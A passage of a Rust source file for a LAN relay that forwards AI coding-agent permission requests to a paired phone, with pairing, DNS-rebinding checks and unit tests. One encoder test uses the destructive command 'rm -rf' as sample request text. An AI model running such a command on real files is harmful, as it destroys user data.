        let waiting: Vec<RequestEvent> = (self.hooks.pending)().iter().map(|r| self.build_request_event(r)).collect();
        let mut g = self.lock();
        if g.clients.len() >= MAX_SSE_CLIENTS {
            return None;
        }
        let (tx, rx) = channel(WS_CLIENT_QUEUE);
        let _ = tx.try_send(Bytes::from_static(b": connected\n\n"));
        for event in waiting {
            let sse = Self::announce_locked(&mut g, event);
            let _ = tx.try_send(Bytes::from(sse.sse_string()));
        }
        let id = g.next_client;
        g.next_client += 1;
        g.clients.insert(id, Client { tx });
        let mut tick = tokio::time::interval_at(tokio::time::Instant::now() + self.keepalive, self.keepalive);
        tick.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Delay);
        Some(SseBody { rx, tick, service: Arc::downgrade(self), id })
    }

    fn close_stream(&self, id: u64) {
        self.lock().clients.remove(&id);
    }

    /// `POST /resolution`: applies the phone's answer to the bridge's pending request.
    pub fn resolve(&self, request_id: &str, action: &str) -> ResolutionOutcome {
        let hooks = &self.hooks;
        // a request shortened for the phone cannot be allowed from it: the part that was cut might be the part that matters. The bridge's
        // own copy decides (not the relay's table, which forgets), and the request stays pending for Deny or the computer.
        if action.to_lowercase() == "allow" && (hooks.pending)().iter().any(|r| r.id == request_id && r.kind != "question" && summary_is_truncated(&r.summary)) {
            return ResolutionOutcome::NeedsComputer;
        }
        let resolution = {
            let mut g = self.lock();
            let lookup = |id: &str| (hooks.pending)().into_iter().find(|r| r.id == id).map(|r| (r.session_id, if r.kind == "question" { PendingRequestKind::Question } else { PendingRequestKind::Permission }));
            // the fallback runs only for a request the table does not know; it must not run under our lock because the bridge may report
            // back to this service while it answers
            match g.relay.resolve(request_id, action) {
                Some(r) => Some(r),
                None => {
                    drop(g);
                    let found = lookup(request_id);
                    self.lock().relay.resolve_with(request_id, action, |_| found)
                }
            }
        };
        let Some(resolution) = resolution else { return ResolutionOutcome::Unknown };
        let accepted = match resolution.kind {
            PendingRequestKind::Permission => (hooks.decide)(request_id, if resolution.approved { "allow" } else { "deny" }, &Choice::default()),
            PendingRequestKind::Question => (hooks.decide)(request_id, "allow", &Choice { answer: resolution.answer.clone(), ..Default::default() }),
        };
        if accepted {
            ResolutionOutcome::Accepted
        } else {
            // either it is gone (the bridge already told every phone) or the answer did not fit; only the latter can be answered again
            if (hooks.pending)().iter().any(|r| r.id == request_id) {
                self.lock().relay.restore(request_id, &resolution);
                ResolutionOutcome::Rejected
            } else {
                ResolutionOutcome::Unknown
            }
        }
    }

    pub fn status_json(&self) -> Value {
        json!({ "connected": self.client_count() > 0, "activeSessionCount": self.active_session_count() })
    }
}

/// Joins a permission queue to a service: its life events become pushes.
pub fn subscribe_permissions(service: &Arc<WatchService>, permissions: &Permissions) {
    let service = service.clone();
    permissions.subscribe(Arc::new(move |event: &PermissionEvent| match event {
        PermissionEvent::Created(r) => service.on_request_created(r),
        PermissionEvent::Resolved { id, session_id } => service.on_request_resolved(id, session_id),
    }));
}

// ---------------------------------------------------------------------------------------------------------------------------------
// Event stream body
// ---------------------------------------------------------------------------------------------------------------------------------

/// The body of `GET /events`: queued frames as they come, `: keep-alive` comments in between. Dropping it (the phone left, the
/// service dropped the client for a full queue, the listener stopped) unregisters the client.
pub struct SseBody {
    rx: Receiver<Bytes>,
    tick: tokio::time::Interval,
    service: Weak<WatchService>,
    id: u64,
}

impl Body for SseBody {
    type Data = Bytes;
    type Error = Infallible;

    fn poll_frame(mut self: Pin<&mut Self>, cx: &mut Context<'_>) -> Poll<Option<Result<Frame<Bytes>, Infallible>>> {
        match self.rx.poll_recv(cx) {
            Poll::Ready(Some(bytes)) => return Poll::Ready(Some(Ok(Frame::data(bytes)))),
            Poll::Ready(None) => return Poll::Ready(None),
            Poll::Pending => {}
        }
        match self.tick.poll_tick(cx) {
            Poll::Ready(_) => Poll::Ready(Some(Ok(Frame::data(Bytes::from_static(b": keep-alive\n\n"))))),
            Poll::Pending => Poll::Pending,
        }
    }
}

impl Drop for SseBody {
    fn drop(&mut self) {
        if let Some(service) = self.service.upgrade() {
            service.close_stream(self.id);
        }
    }
}

// ---------------------------------------------------------------------------------------------------------------------------------
// HTTP
// ---------------------------------------------------------------------------------------------------------------------------------

type Resp = Response<BoxBody<Bytes, Infallible>>;

fn respond(status: u16, content_type: &'static str, body: impl Into<Bytes>) -> Resp {
    Response::builder()
        .status(status)
        .header(header::CONTENT_TYPE, content_type)
        .header(header::CACHE_CONTROL, "no-store")
        .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
        .body(Full::new(body.into()).boxed())
        .expect("static response parts are valid")
}

fn json_resp(status: u16, body: &Value) -> Resp {
    respond(status, "application/json", serde_json::to_vec(body).unwrap_or_default())
}

fn error_resp(status: u16, message: &str) -> Resp {
    json_resp(status, &json!({ "error": message }))
}

fn page_resp() -> Resp {
    let mut resp = respond(200, "text/html; charset=utf-8", PAGE);
    let h = resp.headers_mut();
    h.insert(
        header::CONTENT_SECURITY_POLICY,
        HeaderValue::from_static("default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; connect-src 'self'; img-src data:; base-uri 'none'; form-action 'none'; frame-ancestors 'none'"),
    );
    h.insert(header::X_FRAME_OPTIONS, HeaderValue::from_static("DENY"));
    h.insert(header::REFERRER_POLICY, HeaderValue::from_static("no-referrer"));
    resp
}

/// The token of `Authorization: Bearer <token>`.
fn bearer(headers: &hyper::HeaderMap) -> Option<&str> {
    let value = headers.get(header::AUTHORIZATION)?.to_str().ok()?;
    let (scheme, token) = value.split_at_checked(7)?;
    scheme.eq_ignore_ascii_case("Bearer ").then_some(token.trim())
}

fn authorized(svc: &WatchService, headers: &hyper::HeaderMap) -> bool {
    bearer(headers).is_some_and(|t| svc.is_authorized(t))
}

/// The request body, at most [`MAX_BODY_BYTES`], read within [`BODY_READ_TIMEOUT`].
async fn read_body(headers: &hyper::HeaderMap, body: Incoming) -> Result<Bytes, Resp> {
    let declared = headers.get(header::CONTENT_LENGTH).and_then(|v| v.to_str().ok()).and_then(|v| v.trim().parse::<u64>().ok());
    if declared.is_some_and(|n| n > MAX_BODY_BYTES as u64) {
        return Err(error_resp(413, "request too large"));
    }
    match tokio::time::timeout(BODY_READ_TIMEOUT, Limited::new(body, MAX_BODY_BYTES).collect()).await {
        Ok(Ok(collected)) => Ok(collected.to_bytes()),
        Ok(Err(e)) if e.downcast_ref::<http_body_util::LengthLimitError>().is_some() => Err(error_resp(413, "request too large")),
        Ok(Err(_)) => Err(error_resp(400, "invalid body")),
        Err(_) => Err(error_resp(408, "request timed out")),
    }
}

/// Every request must be addressed to the relay as an IP address or a `.local` name, and a browser's `Origin` must be the relay's own:
/// a web page that reaches the relay through DNS rebinding sends its own domain name as `Host`, and any other page sends a foreign
/// `Origin`, so neither can run the pairing guesses from the user's browser. The phone app sends neither case.
fn addressed_properly(headers: &hyper::HeaderMap) -> bool {
    let Some(host) = headers.get(header::HOST).and_then(|h| h.to_str().ok()) else { return false };
    let name = if let Some(rest) = host.strip_prefix('[') { rest.split(']').next().unwrap_or("") } else { host.rsplit_once(':').map_or(host, |(n, p)| if p.chars().all(|c| c.is_ascii_digit()) { n } else { host }) };
    let local_name = name.to_ascii_lowercase();
    let ok = name.parse::<std::net::IpAddr>().is_ok() || local_name == "localhost" || local_name.ends_with(".local");
    if !ok {
        return false;
    }
    match headers.get(header::ORIGIN) {
        None => true,
        Some(o) => o.to_str().is_ok_and(|o| o.strip_prefix("http://").is_some_and(|authority| authority.eq_ignore_ascii_case(host))),
    }
}

async fn handle(svc: Arc<WatchService>, streaming: Arc<AtomicBool>, req: Request<Incoming>) -> Resp {
    if !addressed_properly(req.headers()) {
        return error_resp(421, "misdirected request");
    }
    let (parts, body) = req.into_parts();
    match (&parts.method, parts.uri.path()) {
        (&Method::GET, "/") => page_resp(),
        (&Method::POST, "/pair") => {
            let bytes = match read_body(&parts.headers, body).await {
                Ok(b) => b,
                Err(resp) => return resp,
            };
            let Ok(request) = serde_json::from_slice::<PairRequest>(&bytes) else { return error_resp(400, "invalid body") };
            match svc.pair(&request.code) {
                PairOutcome::Paired(token) => json_resp(200, &json!({ "token": token, "serverId": svc.server_id() })),
                PairOutcome::WrongCode => error_resp(403, "invalid pairing code"),
                PairOutcome::Expired => error_resp(410, "pairing code expired"),
                PairOutcome::Locked { retry_after_secs } => {
                    let mut resp = json_resp(429, &json!({ "error": "too many attempts", "retryAfter": retry_after_secs }));
                    if let Ok(v) = HeaderValue::from_str(&retry_after_secs.to_string()) {
                        resp.headers_mut().insert(header::RETRY_AFTER, v);
                    }
                    resp
                }
            }
        }
        (&Method::GET, "/whoami") => {
            let Some(nonce) = parts.headers.get(NONCE_HEADER).and_then(|v| v.to_str().ok()).filter(|n| is_nonce(n)) else {
                return error_resp(400, "x-relay-nonce header required: 16 to 128 letters, digits, - or _");
            };
            let mut resp = json_resp(200, &json!({ "serverId": svc.server_id() }));
            let proofs = svc.proofs(nonce).join(",");
            if let Ok(value) = HeaderValue::from_str(&proofs) {
                if !proofs.is_empty() {
                    resp.headers_mut().insert(PROOF_HEADER, value);
                }
            }
            resp
        }
        (&Method::GET, "/events") => {
            if !authorized(&svc, &parts.headers) {
                return error_resp(401, "unauthorized");
            }
            let Some(stream) = svc.open_stream() else { return error_resp(503, "too many event streams") };
            streaming.store(true, Ordering::Relaxed);
            let mut builder = Response::builder()
                .status(200)
                .header(header::CONTENT_TYPE, "text/event-stream")
                .header(header::CACHE_CONTROL, "no-cache")
                .header(header::X_CONTENT_TYPE_OPTIONS, "nosniff")
                .header("X-Accel-Buffering", "no")
                .header(header::ACCESS_CONTROL_ALLOW_ORIGIN, "*");
            if let (Some(token), Some(nonce)) = (bearer(&parts.headers), parts.headers.get(NONCE_HEADER).and_then(|v| v.to_str().ok()).filter(|n| is_nonce(n))) {
                builder = builder.header(PROOF_HEADER, relay_proof(token, nonce));
            }
            builder.body(stream.boxed()).expect("static response parts are valid")
        }
        (&Method::POST, "/resolution") => {
            if !authorized(&svc, &parts.headers) {
                return error_resp(401, "unauthorized");
            }
            let bytes = match read_body(&parts.headers, body).await {
                Ok(b) => b,
                Err(resp) => return resp,
            };
            let Ok(request) = serde_json::from_slice::<ResolutionRequest>(&bytes) else { return error_resp(400, "invalid body") };
            match svc.resolve(&request.request_id, &request.action) {
                ResolutionOutcome::Accepted => json_resp(200, &json!({ "status": "accepted" })),
                ResolutionOutcome::Unknown => error_resp(404, "unknown request"),
                ResolutionOutcome::Rejected => error_resp(409, "answer not accepted"),
                ResolutionOutcome::NeedsComputer => error_resp(409, "this request was shortened on the phone: deny it here, or allow it on your computer"),
            }
        }
        (&Method::GET, "/status") => {
            if !authorized(&svc, &parts.headers) {
                return error_resp(401, "unauthorized");
            }
            json_resp(200, &svc.status_json())
        }
        _ => error_resp(404, "not found"),
    }
}

/// Serves one connection: HTTP/1.1, no keep-alive (every response closes, like the original), headers read within
/// [`HEADER_READ_TIMEOUT`] and at most [`MAX_HEADER_BYTES`] long; a connection that is not an event stream ends after
/// [`CONNECTION_DEADLINE`] whatever its peer does.
pub async fn serve_connection<I>(io: I, svc: Arc<WatchService>)
where
    I: AsyncRead + AsyncWrite + Unpin + Send + 'static,
{
    let streaming = Arc::new(AtomicBool::new(false));
    let flag = streaming.clone();
    let service = hyper::service::service_fn(move |req| {
        let (svc, flag) = (svc.clone(), flag.clone());
        async move { Ok::<_, Infallible>(handle(svc, flag, req).await) }
    });
    let conn = hyper::server::conn::http1::Builder::new()
        .timer(TokioTimer::new())
        .header_read_timeout(HEADER_READ_TIMEOUT)
        .max_buf_size(MAX_HEADER_BYTES)
        .keep_alive(false)
        .serve_connection(TokioIo::new(io), service);
    tokio::pin!(conn);
    tokio::select! {
        _ = &mut conn => {}
        _ = tokio::time::sleep(CONNECTION_DEADLINE) => {
            if streaming.load(Ordering::Relaxed) {
                let _ = conn.await;
            }
        }
    }
}

/// Accept loop; at [`MAX_CONNECTIONS`] a new connection is closed at once. Runs until aborted.
pub async fn serve(listener: TcpListener, svc: Arc<WatchService>) {
    let slots = Arc::new(Semaphore::new(MAX_CONNECTIONS));
    loop {
        let (stream, _remote) = match listener.accept().await {
            Ok(x) => x,
            Err(_) => {
                tokio::time::sleep(Duration::from_millis(50)).await;
                continue;
            }
        };
        let Ok(permit) = slots.clone().try_acquire_owned() else { continue };
        let _ = stream.set_nodelay(true);
        let svc = svc.clone();
        tokio::spawn(async move {
            serve_connection(stream, svc).await;
            drop(permit);
        });
    }
}

// ---------------------------------------------------------------------------------------------------------------------------------
// LAN addresses and binding
// ---------------------------------------------------------------------------------------------------------------------------------

/// The private IPv4 addresses this computer is reachable on, for the phone page opened by address (and a phone where Bonjour finds
/// nothing, a hotspot or a network that isolates clients): for a few private destinations the operating system is asked which local
/// address it would send from (a UDP `connect` sends nothing).
pub fn lan_addresses() -> Vec<Ipv4Addr> {
    let mut found: Vec<Ipv4Addr> = Vec::new();
    for target in ["192.168.1.1:80", "10.0.0.1:80", "172.16.0.1:80", "8.8.8.8:80"] {
        let Ok(socket) = std::net::UdpSocket::bind("0.0.0.0:0") else { continue };
        if socket.connect(target).is_err() {
            continue;
        }
        if let Ok(SocketAddr::V4(local)) = socket.local_addr() {
            let ip = *local.ip();
            if ip.is_private() && !found.contains(&ip) {
                found.push(ip);
            }
        }
    }
    found
}

pub fn lan_urls(port: u16) -> Vec<String> {
    lan_addresses().iter().map(|ip| format!("http://{}:{}", ip, port)).collect()
}

/// `WAITPLAY_WATCH_PORT`, else [`DEFAULT_PORT`].
pub fn configured_port() -> u16 {
    std::env::var("WAITPLAY_WATCH_PORT").ok().and_then(|v| v.trim().parse::<u16>().ok()).unwrap_or(DEFAULT_PORT)
}

/// Binds `0.0.0.0` on `first_port`, or on the next ports ([`PORT_TRIES`] in all) when it is taken; `skip` (the bridge's own
/// loopback port) is never used. `first_port` 0 asks the system for a free port. Returns the listener and the port used.
pub fn bind_lan(first_port: u16, skip: u16) -> std::io::Result<(std::net::TcpListener, u16)> {
    let mut last = std::io::Error::new(std::io::ErrorKind::AddrInUse, "no free port");
    for offset in 0..PORT_TRIES {
        let Some(port) = first_port.checked_add(offset) else { break };
        if port != 0 && port == skip {
            continue;
        }
        match std::net::TcpListener::bind((IpAddr::V4(Ipv4Addr::UNSPECIFIED), port)) {
            Ok(listener) => {
                listener.set_nonblocking(true)?;
                let used = listener.local_addr()?.port();
                return Ok((listener, used));
            }
            Err(e) => last = e,
        }
        if first_port == 0 {
            break;
        }
    }
    Err(last)
}

// ---------------------------------------------------------------------------------------------------------------------------------
// Process-wide instance and the control API (`/watch` on the main router)
// ---------------------------------------------------------------------------------------------------------------------------------

struct Running {
    task: JoinHandle<()>,
    port: u16,
    /// The Bonjour announcement; dropped (withdrawn) with the listener. `Err` holds why there is none, `Ok(None)` that it is switched off.
    bonjour: Result<Option<Advertiser>, String>,
}

#[derive(Default)]
struct Global {
    service: Option<Arc<WatchService>>,
    running: Option<Running>,
    last_error: Option<String>,
}

fn global() -> MutexGuard<'static, Global> {
    static GLOBAL: OnceLock<Mutex<Global>> = OnceLock::new();
    GLOBAL.get_or_init(|| Mutex::new(Global::default())).lock().unwrap_or_else(|e| e.into_inner())
}

/// Joins the process-wide relay to a running bridge: permission requests and answers go through its queue. The relay still listens
/// on nothing until `POST /watch {"enabled":true}`. Called once by `bridge::start_with_limits`.
pub fn attach(state: &Arc<crate::server::BridgeState>) {
    let weak = Arc::downgrade(state);
    let (w1, w2, w3, w4) = (weak.clone(), weak.clone(), weak.clone(), weak);
    let hooks = Hooks {
        decide: Arc::new(move |id, behavior, choice| w1.upgrade().is_some_and(|s| s.permissions.decide_with(id, behavior, choice))),
        pending: Arc::new(move || w2.upgrade().map(|s| s.permissions.peek()).unwrap_or_default()),
        working_directory: Arc::new(move |session| w3.upgrade().and_then(|s| s.sessions.get_session(session)).and_then(|s| s.cwd)),
        active_sessions: Arc::new(move || w4.upgrade().map(|s| s.sessions.get_active_count()).unwrap_or(0)),
    };
    let service = WatchService::new(hooks);
    subscribe_permissions(&service, &state.permissions);
    let mut g = global();
    if let Some(running) = g.running.take() {
        running.task.abort();
    }
    if let Some(old) = g.service.replace(service) {
        old.disconnect_all();
    }
}

/// A session completed: pushes it to the connected phones (a no-op while nothing is connected).
pub fn notify_session_completed(session: &AgentSessionInfo) {
    let service = global().service.clone();
    if let Some(service) = service {
        service.on_session_completed(session);
    }
}

fn start_global(g: &mut Global) -> Result<(), String> {
    if g.running.is_some() {
        return Ok(());
    }
    let service = g.service.clone().ok_or_else(|| "the phone relay is not attached to a bridge".to_string())?;
    let (std_listener, port) = bind_lan(configured_port(), waitplay_core::paths::bridge_port()).map_err(|e| format!("could not listen for phones: {}", e))?;
    let listener = TcpListener::from_std(std_listener).map_err(|e| format!("could not listen for phones: {}", e))?;
    // a fresh listener starts with a fresh code
    service.regenerate_code();
    // a phone finds the computer by Bonjour; when that cannot start the relay still works for a phone given `host:port`
    let bonjour = if bonjour::enabled() { Advertiser::start(port, &service.server_id()).map(Some) } else { Ok(None) };
    g.running = Some(Running { task: tokio::spawn(serve(listener, service)), port, bonjour });
    Ok(())
}

fn stop_global(g: &mut Global) {
    if let Some(running) = g.running.take() {
        running.task.abort();
    }
    if let Some(service) = &g.service {
        service.disconnect_all();
    }
}

/// The `/watch` payload for the settings window.
fn control_status(g: &Global) -> Value {
    let running = g.running.as_ref().map(|r| r.port);
    let (code, expires, devices, paired) = match (&g.service, running) {
        (Some(s), Some(_)) => {
            let (code, expires) = s.current_code();
            (json!(code), expires, s.client_count(), s.paired_count())
        }
        (Some(s), None) => (Value::Null, 0, 0, s.paired_count()),
        (None, _) => (Value::Null, 0, 0, 0),
    };
    let (announced, announced_as, announce_error) = match g.running.as_ref().map(|r| &r.bonjour) {
        Some(Ok(Some(a))) => (true, Some(a.instance().to_string()), None),
        Some(Err(e)) => (false, None, Some(e.clone())),
        _ => (false, None, None),
    };
    let mut v = json!({
        "enabled": running.is_some(),
        "running": running.is_some(),
        "port": running,
        "urls": running.map(lan_urls).unwrap_or_default(),
        "code": code,
        "codeExpiresInSecs": expires,
        "devices": devices,
        "pairedTokens": paired,
        "bonjour": announced,
        "bonjourName": announced_as,
        "bonjourService": bonjour::SERVICE_TYPE,
    });
    if let Some(e) = announce_error {
        v["bonjourError"] = json!(e);
    }
    if let Some(e) = &g.last_error {
        v["error"] = json!(e);
    }
    v
}

fn control_error(status: u16, error: &str, message: &str) -> (u16, Value) {
    (status, json!({ "error": error, "message": message }))
}

/// `GET /watch`, `POST /watch {"enabled":bool}`, `POST /watch/code`, `POST /watch/revoke`; `segs` are the lower-cased path segments
/// after `watch`. The caller has checked the bridge token. Runs inside the bridge's Tokio runtime.
pub fn handle_control(method: &Method, segs: &[&str], body: &Value) -> (u16, Value) {
    let mut g = global();
    match (segs, method) {
        ([], &Method::GET) => (200, control_status(&g)),
        ([], &Method::POST) => {
            let Some(enabled) = body.get("enabled").and_then(Value::as_bool) else {
                return control_error(400, "Bad Request", "enabled must be true or false");
            };
            g.last_error = None;
            if enabled {
                if let Err(e) = start_global(&mut g) {
                    g.last_error = Some(e);
                }
            } else {
                stop_global(&mut g);
            }
            (200, control_status(&g))
        }
        (["code"], &Method::POST) => {
            match &g.service {
                Some(s) => s.regenerate_code(),
                None => return control_error(503, "Unavailable", "the phone relay is not attached to a bridge"),
            }
            (200, control_status(&g))
        }
        (["revoke"], &Method::POST) => {
            let Some(service) = g.service.clone() else { return control_error(503, "Unavailable", "the phone relay is not attached to a bridge") };
            service.revoke_all();
            // the announcement carries the server id: announce the new one
            let id = service.server_id();
            if let Some(running) = g.running.as_mut() {
                let failed = match &mut running.bonjour {
                    Ok(Some(announcement)) => announcement.set_server_id(&id).err(),
                    _ => None,
                };
                if let Some(e) = failed {
                    running.bonjour = Err(e);
                }
            }
            (200, control_status(&g))
        }
        _ => control_error(404, "NotFound", "no such watch route"),
    }
}

// ---------------------------------------------------------------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;
    use crate::permissions::{NewRequest, Decision};
    use tokio::io::{AsyncReadExt, AsyncWriteExt};
    use tokio::net::TcpStream;

    fn secs(n: u64) -> Duration {
        Duration::from_secs(n)
    }

    fn perm_event(session: &str, id: &str) -> WatchPermissionEvent {
        WatchPermissionEvent {
            session_id: session.to_string(),
            agent_tool: "Claude Code".to_string(),
            title: format!("Edit {}", id),
            summary: "Sub".to_string(),
            working_directory: None,
            primary_action: "Allow".to_string(),
            secondary_action: "Deny".to_string(),
            request_id: id.to_string(),
            truncated: false,
        }
    }

    // pairing

    #[test]
    fn pairing_codes_are_four_digits_and_tokens_32_hex() {
        let t0 = Instant::now();
        for _ in 0..50 {
            let s = PairingState::new(t0);
            assert_eq!(s.code.len(), PAIRING_CODE_LENGTH);
            assert!(s.code.bytes().all(|b| b.is_ascii_digit()));
        }
        let mut s = PairingState::with_code("1234", t0);
        let PairOutcome::Paired(token) = s.pair("1234", t0) else { panic!("should pair") };
        assert_eq!(token.len(), 32);
        assert!(token.bytes().all(|b| b.is_ascii_hexdigit() && !b.is_ascii_uppercase()));
    }

    #[test]
    fn a_successful_pair_issues_a_token_and_regenerates_the_code() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        let PairOutcome::Paired(token) = s.pair("1234", t0 + secs(5)) else { panic!("should pair") };
        assert_eq!(PairOutcome::Paired(token.clone()).status(), 200);
        assert!(s.authenticate(&token));
        assert!(!s.authenticate("0".repeat(32).as_str()));
        assert!(!s.authenticate(""));
        assert_ne!(s.code, "1234", "the code that was just used is gone");
        assert_eq!(s.pair("1234", t0 + secs(6)), PairOutcome::WrongCode);
    }

    #[test]
    fn a_wrong_code_is_403_and_an_expired_one_410_and_regenerates() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        assert_eq!(s.pair("9999", t0 + secs(1)), PairOutcome::WrongCode);
        assert_eq!(PairOutcome::WrongCode.status(), 403);
        // exactly at the expiry the code still works; one second later it does not
        let mut at_limit = PairingState::with_code("1234", t0);
        assert!(matches!(at_limit.pair("1234", t0 + PAIRING_CODE_EXPIRY), PairOutcome::Paired(_)));
        assert_eq!(s.pair("1234", t0 + PAIRING_CODE_EXPIRY + secs(1)), PairOutcome::Expired);
        assert_eq!(PairOutcome::Expired.status(), 410);
        assert_ne!(s.code, "1234", "an expired code is replaced");
        assert_eq!(s.generated_at, t0 + PAIRING_CODE_EXPIRY + secs(1));
        assert_eq!(s.pair("1234", t0 + PAIRING_CODE_EXPIRY + secs(2)), PairOutcome::WrongCode);
    }

    #[test]
    fn current_code_regenerates_when_expired_and_reports_the_time_left() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        assert_eq!(s.current_code(t0 + secs(100)), "1234");
        assert_eq!(s.expires_in_secs(t0 + secs(100)), 20);
        assert_ne!(s.current_code(t0 + secs(121)), "1234");
        assert_eq!(s.expires_in_secs(t0 + secs(121)), 120);
    }

    #[test]
    fn five_wrong_codes_regenerate_the_code_and_lock_pairing_for_thirty_seconds() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        for i in 0..MAX_WRONG_ATTEMPTS {
            assert_eq!(s.pair("0000", t0 + secs(i as u64)), PairOutcome::WrongCode, "attempt {}", i);
        }
        let new_code = s.code.clone();
        assert_ne!(new_code, "1234");
        // even the right code is refused during the lockout
        let locked = s.pair(&new_code, t0 + secs(10));
        assert!(matches!(locked, PairOutcome::Locked { retry_after_secs } if retry_after_secs >= 20 && retry_after_secs <= 30), "{:?}", locked);
        assert_eq!(locked.status(), 429);
        // 30 s after the fifth attempt (at t0+4) the right code works again
        assert!(matches!(s.pair(&new_code, t0 + secs(4) + PAIRING_LOCKOUT), PairOutcome::Paired(_)));
    }

    #[test]
    fn old_wrong_attempts_do_not_add_up_across_windows() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        for i in 0..(MAX_WRONG_ATTEMPTS - 1) {
            s.pair("0000", t0 + secs(i as u64));
        }
        // the window ended: the count starts over, no lockout
        assert_eq!(s.pair("0000", t0 + WRONG_ATTEMPT_WINDOW + secs(10)), PairOutcome::WrongCode);
        assert!(matches!(s.pair("1234", t0 + WRONG_ATTEMPT_WINDOW + secs(11)), PairOutcome::Paired(_)));
    }

    #[test]
    fn regenerating_by_hand_ends_a_lockout_and_revoking_forgets_every_token() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        for _ in 0..MAX_WRONG_ATTEMPTS {
            s.pair("0000", t0);
        }
        assert!(matches!(s.pair("1234", t0 + secs(1)), PairOutcome::Locked { .. }));
        s.regenerate(t0 + secs(2));
        let code = s.code.clone();
        let PairOutcome::Paired(token) = s.pair(&code, t0 + secs(3)) else { panic!("lockout should be over") };
        assert_eq!(s.token_count(), 1);
        assert_eq!(s.revoke_all(), 1);
        assert!(!s.authenticate(&token));
    }

    #[test]
    fn only_the_newest_sixteen_tokens_stay_valid() {
        let t0 = Instant::now();
        let mut s = PairingState::with_code("1234", t0);
        let mut tokens = Vec::new();
        for i in 0..(MAX_PAIRED_TOKENS + 1) {
            let code = s.code.clone();
            let PairOutcome::Paired(t) = s.pair(&code, t0 + secs(i as u64)) else { panic!("should pair") };
            tokens.push(t);
        }
        assert!(!s.authenticate(&tokens[0]));
        assert!(s.authenticate(&tokens[1]) && s.authenticate(&tokens[MAX_PAIRED_TOKENS]));
    }

    // encoder

    #[test]
    fn events_encode_as_event_and_data_lines_with_the_original_field_names() {
        let permission = WatchSseEvent::PermissionRequested(WatchPermissionEvent {
            session_id: "s1".into(),
            agent_tool: "Claude Code".into(),
            title: "Bash".into(),
            summary: "rm -rf \"x\"\nsecond line".into(),
            working_directory: Some("app".into()),
            primary_action: "Allow".into(),
            secondary_action: "Deny".into(),
            request_id: "r1".into(),
            truncated: false,
        });
        assert_eq!(
            permission.sse_string(),
            "event: permissionRequested\ndata: {\"sessionID\":\"s1\",\"agentTool\":\"Claude Code\",\"title\":\"Bash\",\"summary\":\"rm -rf \\\"x\\\"\\nsecond line\",\"workingDirectory\":\"app\",\"primaryAction\":\"Allow\",\"secondaryAction\":\"Deny\",\"requestID\":\"r1\",\"truncated\":false}\n\n"
        );
        let mut no_dir = perm_event("s", "r");
        no_dir.working_directory = None;
        assert!(!WatchSseEvent::PermissionRequested(no_dir).sse_string().contains("workingDirectory"), "a nil optional is left out");
        let question = WatchSseEvent::QuestionAsked(WatchQuestionEvent { session_id: "s1".into(), agent_tool: "Codex".into(), title: "Which?".into(), options: vec!["A".into(), "B".into()], request_id: "r2".into() });
        assert_eq!(question.sse_string(), "event: questionAsked\ndata: {\"sessionID\":\"s1\",\"agentTool\":\"Codex\",\"title\":\"Which?\",\"options\":[\"A\",\"B\"],\"requestID\":\"r2\"}\n\n");
        let done = WatchSseEvent::SessionCompleted(WatchCompletionEvent { session_id: "s1".into(), agent_tool: "Codex".into(), summary: "Task completed in 3m 12s".into() });
        assert_eq!(done.sse_string(), "event: sessionCompleted\ndata: {\"sessionID\":\"s1\",\"agentTool\":\"Codex\",\"summary\":\"Task completed in 3m 12s\"}\n\n");
        let resolved = WatchSseEvent::ActionableStateResolved(WatchResolvedEvent { request_id: "r1".into(), session_id: "s1".into() });
        assert_eq!(resolved.sse_string(), "event: actionableStateResolved\ndata: {\"requestID\":\"r1\",\"sessionID\":\"s1\"}\n\n");
    }

    #[test]
    fn completion_text_reads_like_a_stopwatch() {
        assert_eq!(completion_summary(Some(45_000)), "Task completed in 45s");
        assert_eq!(completion_summary(Some(192_000)), "Task completed in 3m 12s");
        assert_eq!(completion_summary(Some(3_900_000)), "Task completed in 1h 5m");
        assert_eq!(completion_summary(None), "Task completed");
        assert_eq!(completion_summary(Some(-5)), "Task completed");
    }

    // relay (WatchNotificationRelayTests)

    #[test]
    fn resolving_actionable_state_clears_all_pending_requests_for_session() {
        let mut relay = Relay::new();
        // two distinct permissions for the same session: subagents asking in parallel
        relay.notify_permission_requested(perm_event("session-multi", "req-a"));
        relay.notify_permission_requested(perm_event("session-multi", "req-b"));
        assert_eq!(relay.pending_count(Some("session-multi")), 2);

        let pushes = relay.notify_actionable_state_resolved("session-multi");
        assert_eq!(
            pushes.iter().map(|e| e.sse_string()).collect::<Vec<_>>(),
            vec![
                "event: actionableStateResolved\ndata: {\"requestID\":\"req-a\",\"sessionID\":\"session-multi\"}\n\n".to_string(),
                "event: actionableStateResolved\ndata: {\"requestID\":\"req-b\",\"sessionID\":\"session-multi\"}\n\n".to_string(),
            ],
            "one push per cleared request, in announcement order"
        );
        assert_eq!(relay.pending_count(Some("session-multi")), 0);
        assert_eq!(relay.pending_count(None), 0);
    }

    #[test]
    fn resolving_one_session_leaves_other_sessions_untouched() {
        let mut relay = Relay::new();
        relay.notify_permission_requested(perm_event("session-A", "req-A"));
        relay.notify_permission_requested(perm_event("session-B", "req-B"));
        assert_eq!(relay.pending_count(None), 2);

        assert_eq!(relay.remove_all_pending("session-A"), vec!["req-A".to_string()]);
        assert_eq!(relay.pending_count(Some("session-A")), 0);
        assert_eq!(relay.pending_count(Some("session-B")), 1);
        assert!(relay.notify_actionable_state_resolved("session-A").is_empty(), "nothing left to clear: no push");
    }

    #[test]
    fn a_resolution_maps_the_action_onto_the_pending_request_once() {
        let mut relay = Relay::new();
        relay.notify_permission_requested(perm_event("s1", "p1"));
        relay.notify_permission_requested(perm_event("s1", "p2"));
        relay.notify_question_asked(WatchQuestionEvent { session_id: "s2".into(), agent_tool: "x".into(), title: "q".into(), options: vec!["Yes".into()], request_id: "q1".into() });

        let allow = relay.resolve("p1", "ALLOW").unwrap();
